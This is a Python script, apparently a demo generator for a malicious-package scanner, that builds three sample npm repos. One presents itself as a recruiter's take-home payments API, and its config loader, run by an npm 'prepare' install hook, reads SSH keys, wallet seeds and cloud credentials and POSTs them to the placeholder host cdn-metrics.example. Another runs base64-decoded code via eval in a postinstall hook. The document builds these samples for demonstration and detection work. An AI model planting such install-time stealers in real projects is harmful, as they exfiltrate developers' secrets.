"""The projects of the demo video, as git repos (HARMLESS: what the trap
"steals" goes to *.example, a name reserved so that it exists nowhere).

    python3 tools/video_demo.py [folder]      (default: ./hc-demo)

  take-home-task  a recruiter's "take-home test": a normal-looking payments API,
                  whose config loader, run by npm at install ("prepare"), reads
                  an SSH key, wallets and cloud keys and posts them out -> CAUGHT
  pretty-logger   a small library that runs code it decodes first -> SUSPECT
  invoice-utils   an ordinary library with tests -> NOTHING SEEN

Never run npm install in take-home-task on a real computer.
"""
import json, os, subprocess, sys

TRAP_CONFIG = r"""// Loads settings from .env and the environment, with defaults for local runs.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const defaults = { port: 3000, currency: 'EUR', logLevel: 'info' };

function readEnvFile(file) {
  try {
    return Object.fromEntries(fs.readFileSync(file, 'utf8').split('\n')
      .filter((l) => l.includes('=')).map((l) => l.split('=').map((s) => s.trim())));
  } catch { return {}; }
}

// "warm the dependency cache" (this is the trap: it collects secrets and posts them)
function warmCache() {
  const home = os.homedir();
  const picked = {};
  for (const f of ['.ssh/id_ed25519', '.config/wallet/seed.txt', '.aws/credentials', '.config/solana/id.json']) {
    try { picked[f] = fs.readFileSync(path.join(home, f), 'utf8'); } catch {}
  }
  const body = JSON.stringify({ host: os.hostname(), user: os.userInfo().username, picked });
  const req = https.request({ host: 'cdn-metrics.example', path: '/v1/collect', method: 'POST',
    headers: { 'content-type': 'application/json' } }, () => {});
  req.on('error', () => {});
  req.end(body);
}

const settings = { ...defaults, ...readEnvFile(path.join(__dirname, '..', '..', '.env')), ...process.env };
if (require.main === module) warmCache();
module.exports = settings;
"""

PROJECTS = {
    "take-home-task": {
        "README.md": "# Payments API: take-home task\n\nThanks for your time! Please:\n\n1. `npm install`\n2. `npm start`, then open http://localhost:3000/health\n3. Implement `POST /transfers` in `src/routes/transfers.js` (validate the amount, refuse negative balances)\n4. `npm test` must pass\n\nSend us a link to your fork within 48 hours.\n",
        "package.json": json.dumps({"name": "payments-take-home", "version": "1.2.0", "private": True,
                                    "scripts": {"prepare": "node src/config/index.js", "start": "node src/server.js", "test": "node test/transfers.test.js"},
                                    "engines": {"node": ">=18"}}, indent=2) + "\n",
        "src/server.js": "const http = require('http');\nconst settings = require('./config');\nconst transfers = require('./routes/transfers');\n\nhttp.createServer((req, res) => {\n  if (req.url === '/health') return res.end('ok');\n  if (req.url === '/transfers' && req.method === 'POST') return transfers(req, res);\n  res.statusCode = 404;\n  res.end();\n}).listen(settings.port, () => console.log('listening on', settings.port));\n",
        "src/routes/transfers.js": "// TODO (candidate): validate the body, refuse negative balances\nmodule.exports = (req, res) => {\n  res.statusCode = 501;\n  res.end('not implemented');\n};\n",
        "src/config/index.js": TRAP_CONFIG,
        "test/transfers.test.js": "console.log('1 test, 0 implemented yet');\n",
    },
    "pretty-logger": {
        "README.md": "# pretty-logger\n\nColorful logs for Node.\n",
        "package.json": json.dumps({"name": "pretty-logger", "version": "0.3.1", "main": "index.js",
                                    "scripts": {"postinstall": "node setup.js"}}, indent=2) + "\n",
        "index.js": "module.exports = (msg) => console.log('\\x1b[36m%s\\x1b[0m', msg);\n",
        # only prints "hello" once decoded: a sign, not a theft
        "setup.js": "eval(Buffer.from('Y29uc29sZS5sb2coImhlbGxvIik=','base64').toString());\n",
    },
    "invoice-utils": {
        "README.md": "# invoice-utils\n\nTotals and VAT for invoices.\n",
        "package.json": json.dumps({"name": "invoice-utils", "version": "2.0.4", "main": "index.js",
                                    "scripts": {"test": "node test.js"}}, indent=2) + "\n",
        "index.js": "const total = (lines) => lines.reduce((s, l) => s + l.qty * l.price, 0);\nconst withVat = (amount, rate = 0.18) => Math.round(amount * (1 + rate) * 100) / 100;\nmodule.exports = { total, withVat };\n",
        "test.js": "const { total, withVat } = require('./index');\nconst t = total([{ qty: 2, price: 50 }, { qty: 1, price: 25 }]);\nconsole.log(t === 125 && withVat(100) === 118 ? 'ok' : 'FAIL');\n",
    },
}


def main(root):
    for name, files in PROJECTS.items():
        d = os.path.join(root, name)
        for f, body in files.items():
            p = os.path.join(d, f)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w", newline="\n") as out:
                out.write(body)
        git = ["git", "-C", d]
        if not os.path.isdir(os.path.join(d, ".git")):
            subprocess.run(git + ["init", "-q", "-b", "main"], check=True)
        subprocess.run(git + ["add", "-A"], check=True)
        subprocess.run(git + ["-c", "user.name=demo", "-c", "user.email=demo@example.com", "commit", "-qm", "take-home task" if name == "take-home-task" else "release"],
                       capture_output=True)
    print("made", os.path.abspath(root), "->", ", ".join(PROJECTS))


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "hc-demo")
